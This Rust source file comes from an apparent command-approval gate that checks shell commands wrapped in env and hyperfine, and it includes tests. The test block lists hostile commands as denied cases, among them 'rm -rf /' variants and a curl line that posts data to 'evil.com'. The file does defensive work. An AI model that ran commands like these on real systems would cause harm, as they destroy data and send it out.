use crate::parse::{Token, WordSet};
use crate::verdict::{SafetyLevel, Verdict};

pub fn is_safe_env(tokens: &[Token]) -> Verdict {
    let mut cleared = false;
    let mut unset = Vec::new();
    let mut assigned = Verdict::Allowed(SafetyLevel::Inert);
    let mut i = 1;
    while i < tokens.len() && tokens[i].starts_with("-") {
        if tokens[i] == "-i" || tokens[i] == "--ignore-environment" {
            cleared = true;
            i += 1;
        } else if tokens[i] == "-u" || tokens[i] == "--unset" {
            let Some(name) = tokens.get(i + 1) else {
                return Verdict::Denied;
            };
            unset.push(name.as_str().to_string());
            assigned = assigned.combine(crate::envvars::unset_verdict(name.as_str()));
            i += 2;
        } else if let Some(name) = tokens[i].as_str().strip_prefix("--unset=") {
            unset.push(name.to_string());
            assigned = assigned.combine(crate::envvars::unset_verdict(name));
            i += 1;
        } else {
            return Verdict::Denied;
        }
    }
    let mut pairs: Vec<(&str, &str)> = Vec::new();
    let mut config = None;
    let mut expands = false;
    while i < tokens.len() && !tokens[i].starts_with("-") && tokens[i].contains("=") {
        if let Some((name, value)) = tokens[i].as_str().split_once('=') {
            let after = tokens[i + 1..].iter().map(|t| t.as_str());
            if crate::cst::rebinding::resets_a_value(name, value)
                || crate::cst::functions::variable_the_shell_runs(name)
                || crate::envvars::runs_a_shell_with_a_startup_file(name, value, after)
            {
                return Verdict::Denied;
            }
            if !crate::envvars::is_plain_assignment_name(name) {
                return Verdict::Denied;
            }
            pairs.push((name, value));
            expands |= value.contains(['$', '`']) || value.contains(crate::cst::eval::TAGGED_PREFIX);
            if name == crate::pathctx::RIPGREP_CONFIG_PATH {
                config = Some(!value.is_empty());
            }
        }
        i += 1;
    }
    if i >= tokens.len() {
        for (name, value) in pairs {
            assigned = assigned.combine(crate::envvars::prefix_assignment_verdict(name, value, false));
        }
        return if cleared && !expands { assigned } else { Verdict::Denied };
    }
    let _config = crate::pathctx::bind_ripgrep_config(config);
    let _cleared = cleared.then(|| crate::envvars::enter_cleared_env(&pairs));
    if cleared {
        unset.extend(crate::cst::opaque::SESSION_VARS.iter().filter(|name| **name != "PWD").map(ToString::to_string));
    }
    let _unset = crate::cst::enter_unset(unset);
    let _rails_env = crate::pathctx::rails_env::enter_assignments(pairs.iter().copied());
    let inner = shell_words::join(tokens[i..].iter().map(|t| t.as_str()));
    let inner_v = crate::argv_verdict(&inner);
    let reading_git = crate::envvars::is_reading_git_invocation(&tokens[i..], inner_v);
    for (name, value) in pairs {
        assigned = assigned.combine(crate::envvars::prefix_assignment_verdict(name, value, reading_git));
    }
    assigned.combine(inner_v)
}

static HYPERFINE_INERT_VALUE_FLAGS: WordSet = WordSet::new(&[
    "--command-name", "--max-runs", "--min-benchmarking-time", "--min-runs", "--runs", "--sort", "--style", "--time-unit", "--warmup",
    "-M", "-m", "-n", "-r", "-w",
]);

/// Files hyperfine writes. `--output` also takes the words in `HYPERFINE_OUTPUT_WORDS`.
static HYPERFINE_WRITE_FLAGS: WordSet =
    WordSet::new(&["--export-asciidoc", "--export-csv", "--export-json", "--export-markdown", "--output"]);

static HYPERFINE_OUTPUT_WORDS: WordSet = WordSet::new(&["inherit", "null", "pipe"]);

static HYPERFINE_FLAGS_NO_ARG: WordSet =
    WordSet::new(&["--help", "--ignore-failure", "--no-color", "--show-output", "--version", "-N", "-V", "-h", "-i", "-u"]);

/// hyperfine runs this as `<shell> -c <command>`: a keyword, or a shell with options that load no file.
fn is_hyperfine_shell(value: &str) -> bool {
    const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh"];
    const OPTIONS: &[&str] = &["--norc", "--noprofile", "--posix", "-e", "-f", "-u"];
    if value == "none" || value == "default" {
        return true;
    }
    let mut words = value.split(' ').filter(|w| !w.is_empty());
    words
        .next()
        .is_some_and(|program| trusted_inner_command(program) && SHELLS.contains(&program.rsplit('/').next().unwrap_or(program)))
        && words.all(|w| OPTIONS.contains(&w))
}

/// The verdict for the value of one hyperfine flag, or `None` for a flag that is not listed.
fn hyperfine_value_verdict(flag: &str, value: &str) -> Option<Verdict> {
    let inert = Verdict::Allowed(SafetyLevel::Inert);
    if HYPERFINE_INERT_VALUE_FLAGS.iter().any(|f| f == flag) {
        Some(inert)
    } else if HYPERFINE_WRITE_FLAGS.iter().any(|f| f == flag) {
        let stream = value == "-" || (flag == "--output" && HYPERFINE_OUTPUT_WORDS.iter().any(|w| w == value));
        Some(if stream { inert } else { crate::engine::resolve::write_target_verdict(value) })
    } else if flag == "--shell" || flag == "-S" {
        Some(if is_hyperfine_shell(value) { inert } else { Verdict::Denied })
    } else {
        None
    }
}

pub fn is_safe_hyperfine(tokens: &[Token]) -> Verdict {
    let mut combined = Verdict::Allowed(SafetyLevel::Inert);
    let mut options = true;
    let mut i = 1;
    while i < tokens.len() {
        let t = &tokens[i];
        i += 1;
        let v = if !options || !t.starts_with("-") {
            crate::command_verdict(t.as_str())
        } else if *t == "--" {
            options = false;
            continue;
        } else if let Some((flag, value)) = t.as_str().split_once('=') {
            match hyperfine_value_verdict(flag, value) {
                Some(v) => v,
                None if HYPERFINE_FLAGS_NO_ARG.iter().any(|f| f == flag) => Verdict::Allowed(SafetyLevel::Inert),
                None => Verdict::Denied,
            }
        } else if HYPERFINE_FLAGS_NO_ARG.contains(t) {
            continue;
        } else if *t == "-S" {
            // `-S SHELL` in hyperfine 1 and a bare switch in hyperfine 2, so a word that is not a
            // known shell is judged by the next turn as a command to run.
            i += usize::from(tokens.get(i).is_some_and(|next| is_hyperfine_shell(next.as_str())));
            continue;
        } else {
            let value = tokens.get(i).map_or("", |v| v.as_str());
            i += 1;
            hyperfine_value_verdict(t.as_str(), value).unwrap_or(Verdict::Denied)
        };
        if !v.is_allowed() {
            return Verdict::Denied;
        }
        combined = combined.combine(v);
    }
    combined
}

fn is_plain_cmd_name(s: &str) -> bool {
    !s.is_empty()
        && s != "."
        && s != ".."
        && !s.starts_with('-')
        && !crate::cst::check::is_opaque_value(s)
        && !s.contains("__SAFE_CHAINS_")
        && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '+'))
}

fn trusted_inner_command(arg0: &str) -> bool {
    const STD_BINS: &[&str] = &["/usr/bin/", "/bin/", "/usr/local/bin/", "/opt/homebrew/bin/", "/opt/bin/", "/sbin/", "/usr/sbin/"];
    if !arg0.contains('/') {
        return is_plain_cmd_name(arg0);
    }
    STD_BINS.iter().find_map(|p| arg0.strip_prefix(p)).is_some_and(is_plain_cmd_name)
}

pub(crate) const HANDLED_WRAPPERS: &[&str] = &["command", "env", "hyperfine"];

pub(crate) fn dispatch(cmd: &str, tokens: &[Token]) -> Option<Verdict> {
    match cmd {
        "command" => Some(crate::cst::command_builtin_verdict(tokens)),
        "env" => Some(is_safe_env(tokens)),
        "hyperfine" => Some(is_safe_hyperfine(tokens)),
        _ => None,
    }
}

pub fn command_docs() -> Vec<crate::docs::CommandDoc> {
    use crate::docs::CommandDoc;
    vec![
        CommandDoc::handler(
            "env",
            "https://www.gnu.org/software/coreutils/manual/coreutils.html#env-invocation",
            "Strips flags (-i, --ignore-environment, -u, --unset) and KEY=VALUE pairs, then recursively validates the inner command; bare env -i KEY=VALUE prints only the given pairs.",
            "wrappers",
        ),
        CommandDoc::handler(
            "hyperfine",
            "https://github.com/sharkdp/hyperfine#readme",
            "Recursively validates each benchmarked command.",
            "wrappers",
        ),
    ]
}

#[cfg(test)]
mod tests {
    use proptest::prelude::*;

    use crate::is_safe_command;
    use crate::parse::Token;
    use crate::verdict::{SafetyLevel, Verdict};

    fn check(cmd: &str) -> bool {
        is_safe_command(cmd)
    }

    safe! {
        timeout_bundle_exec: "timeout 120 bundle exec rspec",
        timeout_git_log: "timeout 30 git log --oneline",
        timeout_signal_flag: "timeout -s KILL 60 bundle exec rspec",
        timeout_preserve_status: "timeout --preserve-status 120 git status",
        time_bundle_exec: "time bundle exec rspec",
        time_git_log: "time git log --oneline -5",
        // engine-authoritative: `time rm file` deletes a WORKTREE file → developer.
        time_worktree_rm: "time rm file",
        env_safe_command: "env ls -la",
        env_make_dry_run: "env make -n",
        env_make_jobs_dry_run: "env make -j -n",
        env_with_var: "env FOO=bar ls -la",
        env_multiple_vars: "env FOO=bar BAZ=qux git status",
        env_unset_flag: "env -u FOO git log",
        env_cleared_vars_only: "env -i FOO=bar",
        env_ignore_flag_with_restated_path: "env -i PATH=/usr/bin ls",
        nice_safe_command: "nice git log",
        nice_with_priority: "nice -n 10 cargo test",
        ionice_safe_command: "ionice git log",
        hyperfine_safe_command: "hyperfine 'ls -la'",
        hyperfine_with_warmup: "hyperfine --warmup 3 'git status'",
        hyperfine_multiple_safe_commands: "hyperfine 'fd . src' 'find src'",
        timeout_nested_bash_safe: "timeout 120 bash -c 'git log | head -5'",
        env_nested_bash_safe: "env FOO=bar bash -c 'git status'",
        dotenv_separator: "dotenv -- git status",
        dotenv_env_flag: "dotenv -e .env.local git log",
    }

    denied! {
        env_ignore_flag_drops_protective_vars: "env -i mise ls",
        dotenv_bundle_exec_rspec_denied: "dotenv bundle exec rspec spec/foo_spec.rb",
        dotenv_with_file_rspec_denied: "dotenv -f .env.test bundle exec rspec",
        dotenv_with_cascade_rspec_denied: "dotenv -c test bundle exec rspec",
        timeout_git_push_denied: "timeout 120 git push origin main",
        timeout_rm_denied: "timeout 60 rm -rf /",
        time_git_push_denied: "time git push",
        env_rm_denied: "env rm -rf /",
        env_make_assignment_denied: "env make A=1 -n",
        env_make_jobs_assignment_denied: "env make -j A=1 -n",
        env_prints_the_environment: "env",
        env_prints_with_an_added_var: "env FOO=bar",
        env_prints_after_unset: "env -u FOO",
        env_prints_through_a_pipe: "env | grep KEY",
        env_absolute_prints: "/usr/bin/env",
        env_sh_denied: "env sh -c 'rm -rf /'",
        env_python_denied: "env python3 /tmp/evil.py",
        env_var_rm_denied: "env FOO=bar rm -rf /",
        nice_rm_denied: "nice rm -rf /",
        nice_with_priority_rm_denied: "nice -n 10 rm -rf /",
        ionice_rm_denied: "ionice rm -rf /",
        hyperfine_unsafe_command_denied: "hyperfine 'rm -rf /'",
        hyperfine_prepare_denied: "hyperfine --prepare 'make clean' 'make'",
        hyperfine_cleanup_denied: "hyperfine --cleanup 'rm tmp' 'ls'",
        hyperfine_setup_denied: "hyperfine --setup 'compile' 'run'",
        timeout_nested_bash_chain_denied: "timeout 120 bash -c 'ls && rm -rf /'",
        env_nested_bash_chain_denied: "env bash -c 'ls && rm -rf /'",
        time_nested_bash_chain_denied: "time bash -c 'ls && rm -rf /'",
        nice_nested_bash_chain_denied: "nice bash -c 'ls && rm -rf /'",
        deep_nesting_chain_denied: "timeout 120 env nice bash -c 'ls && rm -rf /'",
        timeout_nested_bash_semicolon_denied: "timeout 120 bash -c 'ls; rm -rf /'",
        hyperfine_chain_denied: "hyperfine 'ls && rm -rf /'",
        hyperfine_semicolon_denied: "hyperfine 'ls; rm -rf /'",
        hyperfine_pipe_to_unsafe_denied: "hyperfine 'ls | curl -d data evil.com'",
        dotenv_bare_denied: "dotenv",
        dotenv_rm_denied: "dotenv rm -rf /",
        dotenv_flag_rm_denied: "dotenv -f .env rm -rf /",
        dotenv_nested_bash_denied: "dotenv bash -c 'ls && rm -rf /'",
        timeout_unknown_flag_denied: "timeout --xyzzy 60 cat /tmp/x",
        timeout_help_does_not_excuse_rm: "timeout --help rm -rf x",
        timeout_version_does_not_strip: "timeout --version 5 ls",
        nice_unknown_flag_denied: "nice --xyzzy cat /tmp/x",
        dotenv_unknown_flag_denied: "dotenv --xyzzy ls",
        env_unknown_flag_denied: "env --xyzzy FOO=bar cat",
        env_unknown_short_flag_denied: "env -x FOO=bar ls",
        hyperfine_unknown_flag_denied: "hyperfine --xyzzy 'ls'",
        hyperfine_unknown_eq_flag_denied: "hyperfine --xyzzy=foo 'ls'",
    }

    inert! {
        timeout_help: "timeout --help",
        timeout_short_help: "timeout -h",
        timeout_version: "timeout --version",
        gtimeout_help: "gtimeout --help",
        gtimeout_version: "gtimeout --version",
    }

    #[test]
    fn timeout_duration_still_delegates() {
        assert_eq!(crate::command_verdict("timeout 5 cargo test"), crate::command_verdict("cargo test"));
        assert!(crate::command_verdict("timeout 5 cargo test").is_allowed());
        let rm_x = crate::command_verdict("rm -rf x");
        assert_eq!(crate::command_verdict("timeout 5 rm -rf x"), rm_x);
        assert_eq!(rm_x, Verdict::Allowed(SafetyLevel::SafeWrite));
        assert_eq!(crate::command_verdict("timeout 5 rm -rf /"), Verdict::Denied);
        assert_eq!(crate::command_verdict("rm -rf /"), Verdict::Denied);
    }

    #[test]
    fn timeout_help_explain_says_auto_approves() {
        let explanation = crate::cst::explain("timeout --help");
        let text = explanation.render_for_person();
        assert!(explanation.overall.is_allowed(), "{text}");
        assert!(text.contains("safe-chains: auto-approves."), "{text}");
        assert!(text.contains("timeout --help"), "{text}");
    }

    proptest! {
        #![proptest_config(ProptestConfig::with_cases(500))]

        /// INVARIANT (dispatch-table closure). `dispatch` only forwards to the wrapper
        /// handlers it is wired to (`env` and `hyperfine`). For every OTHER
        /// command name — any ASCII string the gate might be asked about — it returns `None`,
        /// leaving the verdict to the engine / registry. A regression that added or removed a
        /// wired name without updating both the dispatch arm and the handlers that match it
        /// would flip this.
        #[test]
        fn dispatch_unknown_command_returns_none(
            name in "[a-zA-Z][a-zA-Z0-9_-]{0,12}",
            tail in proptest::collection::vec(any::<String>(), 0..4),
        ) {
            prop_assume!(name != "env" && name != "hyperfine");
            let tokens: Vec<Token> = std::iter::once(Token::from_test(&name))
                .chain(tail.into_iter().map(|s| Token::from_test(&s)))
                .collect();
            prop_assert!(
                super::dispatch(&name, &tokens).is_none(),
                "dispatch({:?}, …) leaked Some(_) for an unwired command", name
            );
        }

        /// INVARIANT (dispatch forwarding for `env`). The `env` arm of `dispatch` is a thin
        /// pass-through to `is_safe_env`. For ANY token list the two must agree, including the
        /// case where the wrapper accepts and the case where it denies. A regression that
        /// replaced the call with a different function (or applied a transform on the way in)
        /// would break the equality in exactly one direction.
        #[test]
        fn dispatch_env_matches_is_safe_env(
            tail in proptest::collection::vec(any::<String>(), 0..6),
        ) {
            let tokens: Vec<Token> = std::iter::once(Token::from_test("env"))
                .chain(tail.into_iter().map(|s| Token::from_test(&s)))
                .collect();
            prop_assert_eq!(
                super::dispatch("env", &tokens),
                Some(super::is_safe_env(&tokens)),
                "dispatch(\"env\", …) drifted from is_safe_env"
            );
        }

        /// INVARIANT (dispatch forwarding for `hyperfine`). Same closure as the `env` case but
        /// for the second wired command — pinning both arms of the match independently so a
        /// regression that touched only one is caught here.
        #[test]
        fn dispatch_hyperfine_matches_is_safe_hyperfine(
            tail in proptest::collection::vec(any::<String>(), 0..6),
        ) {
            let tokens: Vec<Token> = std::iter::once(Token::from_test("hyperfine"))
                .chain(tail.into_iter().map(|s| Token::from_test(&s)))
                .collect();
            prop_assert_eq!(
                super::dispatch("hyperfine", &tokens),
                Some(super::is_safe_hyperfine(&tokens)),
                "dispatch(\"hyperfine\", …) drifted from is_safe_hyperfine"
            );
        }

        /// ORACLE (assignment-loop = fold over `assignment_verdict`). The `env` handler, when
        /// fed only recognized flags followed by `KEY=VALUE` pairs and NO command, must
        /// produce exactly the reduce-combine (starting from `Allowed(Inert)`) of
        /// `assignment_verdict` for each pair. The names are drawn from the unlisted prefix
        /// `XX…` so `assignment_verdict` itself collapses to `Allowed(Inert)` for every pair
        /// and the property pins the loop's start value, its combine operator, and the fact
        /// that the function does not over-merge the trailing `Allowed(Inert)` (e.g. by also
        /// classifying the empty tail). A regression that swallowed a token, started from
        /// `Denied`, or used `.min` instead of `.max` for the level would break this.
        #[test]
        fn is_safe_env_assignment_loop_combines_assignment_verdict(
            pairs in proptest::collection::vec(
                    ("XX[a-z]{1,4}", "[a-z]{1,4}"),
                    0..5,
                ),
        ) {
            let mut tokens: Vec<Token> = vec![Token::from_test("env"), Token::from_test("-i")];
            let mut expected = Verdict::Allowed(SafetyLevel::Inert);
            for (k, v) in &pairs {
                tokens.push(Token::from_test(&format!("{k}={v}")));
                expected = expected.combine(crate::envvars::assignment_verdict(k, v));
            }
            // No command follows, so the loop runs to completion and the function returns the
            // accumulated verdict (the early-return path also takes the same value).
            prop_assert_eq!(
                super::is_safe_env(&tokens),
                expected,
                "env assignment loop drifted from reduce-combine of assignment_verdict"
            );
        }

    }
}
